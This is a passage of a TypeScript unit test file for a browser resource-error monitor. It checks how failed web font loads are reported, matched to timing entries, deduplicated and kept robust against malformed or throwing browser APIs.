    const { events, fire } = fontSetup();
    fire([
      { family: 'Inter', weight: '400' },
      { family: 'Inter', weight: '700' },
      { family: 'Inter', weight: '700', style: 'italic' },
    ]);
    const details = events
      .filter(([s]) => s === 'error')
      .map(([, e]) => (e.custom as { error: string }).error);
    expect(details).toEqual([
      'FontFace "Inter" style=normal weight=400',
      'FontFace "Inter" style=normal weight=700',
      'FontFace "Inter" style=italic weight=700',
    ]);
  });

  it('no address while another face is still loading (its failed entry may belong to that face), whichever position it has', () => {
    const e = entry('https://f.test/a.woff2');
    const loading = fontSetup({ entries: [e], faces: [{ family: 'Other', status: 'loading' }] });
    loading.fire([face]);
    expect(loading.events[1]?.[1].url).toBe('font-face:Inter');
    const first = fontSetup({
      entries: [e],
      faces: [
        { family: 'A', status: 'loading' },
        { family: 'B', status: 'loaded' },
      ],
    });
    first.fire([face]);
    expect(first.events[1]?.[1].url).toBe('font-face:Inter');
    const idle = fontSetup({ entries: [e], faces: [{ family: 'Other', status: 'loaded' }] });
    idle.fire([face]);
    expect(idle.events[1]?.[1].url).toBe('https://f.test/a.woff2');
  });

  it('a font set whose forEach throws costs nothing in the live handler', () => {
    const listeners: Array<(e: Event) => void> = [];
    const env = {
      addEventListener: () => undefined,
      removeEventListener: () => undefined,
      fonts: {
        addEventListener: (_t: string, l: (e: Event) => void) => listeners.push(l),
        removeEventListener: () => undefined,
        forEach: () => {
          throw new Error('x');
        },
      },
    } as unknown as ResourceErrorEnv;
    const events: NetworkEvent[] = [];
    createResourceErrorSource(env).onAny((_s, e) => events.push(e));
    expect(() =>
      listeners[0]?.({ fontfaces: [{ family: 'F' }], isTrusted: true } as unknown as Event),
    ).not.toThrow();
    expect(events).toEqual([]);
  });

  it('two distinct faces with identical descriptors are two failures (the placeholder key carries face identity)', () => {
    const { events, fire } = fontSetup();
    fire([
      { family: 'Inter', weight: '400' },
      { family: 'Inter', weight: '400' },
    ]);
    const errors = events.filter(([s]) => s === 'error');
    expect(errors).toHaveLength(2);
    expect(errors[0]?.[1].url).toBe('font-face:Inter');
    expect(errors[1]?.[1].url).toBe('font-face:Inter');
  });

  it('the event size, not the new-face count, decides address eligibility (an already-reported face in the event)', () => {
    const e = entry('https://f.test/a.woff2');
    const { events, fire } = fontSetup({ entries: [e] });
    const a = { family: 'A' };
    const b = { family: 'B' };
    fire([a, b]); // two faces: placeholders for both
    fire([a, b, { family: 'C' }]); // a and b already reported; C alone is new, but the event had three faces
    const urls = events.filter(([s]) => s === 'error').map(([, x]) => x.url);
    expect(urls).toEqual(['font-face:A', 'font-face:B', 'font-face:C']);
  });

  it('a resolved font address shares the throttle key with an element failure of the same URL, in either order', () => {
    const url = 'https://f.test/a.woff2';
    const run = (elementFirst: boolean) => {
      const win: Listener[] = [];
      const fontL: Listener[] = [];
      const env = {
        addEventListener: (_t: string, l: Listener) => win.push(l),
        removeEventListener: () => undefined,
        performance: {
          getEntriesByName: () => [],
          getEntriesByType: () => [entry(url)],
          now: () => 1000,
        },
        fonts: {
          addEventListener: (_t: string, l: Listener) => fontL.push(l),
          removeEventListener: () => undefined,
        },
      } as unknown as ResourceErrorEnv;
      const events: Array<[NetworkStage, NetworkEvent]> = [];
      createResourceErrorSource(env, { now: () => 5 }).onAny((s, e) => events.push([s, e]));
      const element = () =>
        win[0]?.({ target: el('LINK', { rel: 'preload', href: url }) } as unknown as Event);
      const font = () => fontL[0]?.({ fontfaces: [face], isTrusted: true } as unknown as Event);
      if (elementFirst) {
        element();
        font();
      } else {
        font();
        element();
      }
      return events.filter(([s]) => s === 'error');
    };
    expect(run(true)).toHaveLength(1);
    expect(run(false)).toHaveLength(1);
  });

  it('the realistic set at event time (the failed face itself in error, unused faces unloaded) still resolves the address', () => {
    const faces: Array<Record<string, unknown>> = [];
    const { events, fire } = fontSetup({ entries: [entry('https://f.test/a.woff2')], faces });
    faces.push({ family: 'Inter', status: 'error' }, { family: 'Unused', status: 'unloaded' });
    fire([face]);
    expect(events[1]?.[1].url).toBe('https://f.test/a.woff2');
  });

  it('treats 400 as a failure and 399 as not', () => {
    const at = (status: number) => {
      const { events, fire } = fontSetup({
        entries: [entry('https://f.test/a.woff', { responseStatus: status })],
      });
      fire([face]);
      return events[1]?.[1].url;
    };
    expect(at(400)).toBe('https://f.test/a.woff');
    expect(at(399)).toBe('font-face:Inter');
  });

  it('counts a duplicated candidate once and ignores a malformed entry', () => {
    const { events, fire } = fontSetup({
      entries: [entry(42 as never), entry('https://f.test/a.otf'), entry('https://f.test/a.otf')],
    });
    fire([face]);
    expect(events[1]?.[1].url).toBe('https://f.test/a.otf');
  });

  it('falls back to defaults for a face without descriptors, and bounds the family', () => {
    const { events, fire } = fontSetup();
    fire([{}, { family: 'x'.repeat(500) }]);
    const errors = events.filter(([s]) => s === 'error').map(([, e]) => e);
    expect(errors[0]?.url).toBe('font-face:unknown');
    expect(errors[0]?.custom).toEqual({ error: 'FontFace "unknown" style=normal weight=normal' });
    expect(errors[1]?.url).toBe(`font-face:${'x'.repeat(200)}`);
  });

  it('a family cut inside a surrogate pair still reports (no half character, no thrown encode)', () => {
    const { events, fire } = fontSetup();
    fire([{ family: `${'a'.repeat(199)}\u{1F600}` }, { family: 'Next' }]);
    const urls = events.filter(([s]) => s === 'error').map(([, e]) => e.url);
    expect(urls).toEqual([`font-face:${'a'.repeat(199)}`, 'font-face:Next']);
  });

  it('a lone surrogate in a family name costs only that name its odd character, never the other faces', () => {
    const { events, fire } = fontSetup();
    fire([{ family: 'a\uDC00b' }, { family: 'Next' }]);
    expect(events.filter(([s]) => s === 'error').map(([, e]) => e.url)).toEqual([
      'font-face:ab',
      'font-face:Next',
    ]);
  });

  it('empty descriptors fall back to the defaults', () => {
    const { events, fire } = fontSetup();
    fire([{ family: '', style: '', weight: '' }]);
    expect(events[1]?.[1].url).toBe('font-face:unknown');
    expect(events[1]?.[1].custom).toEqual({
      error: 'FontFace "unknown" style=normal weight=normal',
    });
  });

  it('keeps a #fragment-bearing font address and a single-quoted family', () => {
    const { events, fire } = fontSetup({ entries: [entry('https://f.test/a.woff2#x')] });
    fire([{ family: "'Inter'" }]);
    expect(events[1]?.[1].url).toBe('https://f.test/a.woff2#x');
    expect(events[1]?.[1].custom).toEqual({ error: 'FontFace "Inter" style=normal weight=normal' });
  });

  it('encodes the family in the placeholder address', () => {
    const { events, fire } = fontSetup();
    fire([{ family: "My Font's/1" }]);
    expect(events[1]?.[1].url).toBe("font-face:My%20Font's%2F1");
  });

  it('credits a font address to one failure only (an already-claimed entry is never reused)', () => {
    const { events, fire } = fontSetup({ entries: [entry('https://f.test/a.woff2')] });
    fire([face]);
    fire([{ ...face }]); // a different FontFace object, same entry already claimed: placeholder, own key
    expect(events.filter(([s]) => s === 'error').map(([, e]) => e.url)).toEqual([
      'https://f.test/a.woff2',
      'font-face:Inter',
    ]);
  });

  it('reports faces that had already failed when the source starts, and only those', () => {
    const { events } = fontSetup({
      faces: [
        { family: 'Bad', status: 'error' },
        { family: 'Good', status: 'loaded' },
        { family: 'Pending', status: 'loading' },
        { family: 'Idle', status: 'unloaded' },
      ],
    });
    expect(events.filter(([s]) => s === 'error').map(([, e]) => e.url)).toEqual(['font-face:Bad']);
  });

  it('a face that failed before the source started gets no address, even with a matching entry', () => {
    const { events } = fontSetup({
      faces: [{ family: 'Early', status: 'error' }],
      entries: [entry('https://f.test/early.woff2')],
    });
    expect(events[1]?.[1].url).toBe('font-face:Early');
  });

  it('without a clock an address is never credited', () => {
    const { events, fire } = fontSetup({
      entries: [entry('https://f.test/a.woff2')],
      noClock: true,
    });
    fire([face]);
    expect(events[1]?.[1].url).toBe('font-face:Inter');
  });

  it('a throwing clock leaves the address unknown', () => {
    const listeners: Array<(e: Event) => void> = [];
    const env = {
      addEventListener: () => undefined,
      removeEventListener: () => undefined,
      performance: {
        getEntriesByName: () => [],
        getEntriesByType: () => [entry('https://f.test/a.woff2')],
        now: () => {
          throw new Error('x');
        },
      },
      fonts: {
        addEventListener: (_t: string, l: (e: Event) => void) => listeners.push(l),
        removeEventListener: () => undefined,
      },
    } as unknown as ResourceErrorEnv;
    const urls: string[] = [];
    createResourceErrorSource(env).onAny((s, e) => s === 'error' && urls.push(e.url));
    listeners[0]?.({ fontfaces: [{ family: 'F' }], isTrusted: true } as unknown as Event);
    expect(urls).toEqual(['font-face:F']);
  });

  it('ignores null and primitive entries in fontfaces', () => {
    const { events, fire } = fontSetup();
    fire([null, 'x', 7, { family: 'Real' }]);
    expect(events.filter(([s]) => s === 'error').map(([, e]) => e.url)).toEqual(['font-face:Real']);
  });

  it('ignores a loadingerror dispatched by a page script (isTrusted false)', () => {
    const { events, fire } = fontSetup();
    fire([face], false);
    expect(events).toEqual([]);
  });

  it('an entry left over from an ambiguous or pre-start failure is never credited to a later face', () => {
    const left = entry('https://f.test/a.woff2');
    const pre = fontSetup({ faces: [{ family: 'Early', status: 'error' }], entries: [left] });
    pre.fire([{ family: 'Later' }]);
    expect(pre.events.filter(([s]) => s === 'error').map(([, e]) => e.url)).toEqual([
      'font-face:Early',
      'font-face:Later',
    ]);
  });

  it('keeps the FULL address as key for a long URL: status found, claimed once, only the reported URL clipped', () => {
    const long = `https://f.test/${'a'.repeat(3000)}.woff2`;
    const e = entry(long);
    const { events, fire } = fontSetup({ entries: [e], byName: [e] });
    fire([face]);
    fire([{ ...face }]);
    const errors = events.filter(([s]) => s === 'error').map(([, x]) => x);
    expect(errors[0]?.url).toHaveLength(2048);
    expect(errors[0]?.status).toBe(404);
    expect(errors[1]?.url).toBe('font-face:Inter');
  });

  it('replays early element failures BEFORE the faces that had already failed (chronological order)', () => {
    const early = {
      take: () => [
        { kind: 'img', url: 'https://x.test/1.png', key: 'https://x.test/1.png', at: 1 },
      ],
    };
    const events: Array<[NetworkStage, NetworkEvent]> = [];
    const env = {
      addEventListener: () => undefined,
      removeEventListener: () => undefined,
      fonts: {
        addEventListener: () => undefined,
        removeEventListener: () => undefined,
        forEach: (cb: (f: unknown) => void) => cb({ family: 'Bad', status: 'error' }),
      },
    } as unknown as ResourceErrorEnv;
    createResourceErrorSource(env, { now: () => 9, early }).onAny((s, e) => events.push([s, e]));
    expect(events.filter(([s]) => s === 'error').map(([, e]) => e.url)).toEqual([
      'https://x.test/1.png',
      'font-face:Bad',
    ]);
  });

  it('ignores an event without a fontfaces array', () => {
    const { events, fire } = fontSetup();
    fire(undefined);
    fire('nope');
    expect(events).toEqual([]);
  });

  it('works on a set without forEach, and removes the listener on deactivation', () => {
    const { events, listeners, removed, off } = fontSetup({ forEach: false });
    expect(events).toEqual([]);
    expect(listeners.has('loadingerror')).toBe(true);
    off();
    expect(removed).toEqual(['loadingerror']);
  });

  it('a hostile font set costs nothing', () => {
    const env = {
      addEventListener: () => undefined,
      removeEventListener: () => undefined,
      fonts: {
        addEventListener: () => {
          throw new Error('x');
        },
        removeEventListener: () => {
          throw new Error('x');
        },
      },
    } as unknown as ResourceErrorEnv;
    const source = createResourceErrorSource(env);
    const off = source.onAny(() => undefined);
    expect(() => off()).not.toThrow();
  });

  it('a throwing timing API leaves the address unknown', () => {
    const env = {
      addEventListener: () => undefined,
      removeEventListener: () => undefined,
      performance: {
        now: () => 1000,
        getEntriesByName: () => [],
        getEntriesByType: () => {
          throw new Error('x');
        },
      },
      fonts: {
        addEventListener: (_t: string, l: (e: Event) => void) =>
          l({ fontfaces: [{ family: 'F' }] } as unknown as Event),
        removeEventListener: () => undefined,
      },
    } as unknown as ResourceErrorEnv;
    const events: NetworkEvent[] = [];
    createResourceErrorSource(env).onAny((s, e) => s === 'error' && events.push(e));
    expect(events[0]?.url).toBe('font-face:F');
  });

  it('no fonts surface: nothing to watch', () => {
    const { events } = setup();
    expect(events).toEqual([]);
  });
});

describe('resource error source: ids survive a relaunch (carrier-scoped counter, #831)', () => {
  const failOnce = (carrier: object) => {
    const added: Listener[] = [];
    const source = createResourceErrorSource(
      { addEventListener: (_t, l) => added.push(l), removeEventListener: () => undefined },
      { now: () => 1, carrier },
    );
    const ids: string[] = [];
    const off = source.onAny((_s, e) => ids.push(e.id));
    added[0]?.({
      target: { nodeType: 1, tagName: 'IMG', src: 'https://x.test/a.png' },
    } as unknown as Event);
    off();
    return ids;
  };

  it('a second source on the same carrier continues the sequence; another carrier starts again', () => {
    const carrier = {};
    expect(failOnce(carrier)).toEqual(['r1', 'r1']);
    expect(failOnce(carrier)).toEqual(['r2', 'r2']);
    expect(failOnce({})).toEqual(['r1', 'r1']);
  });
});
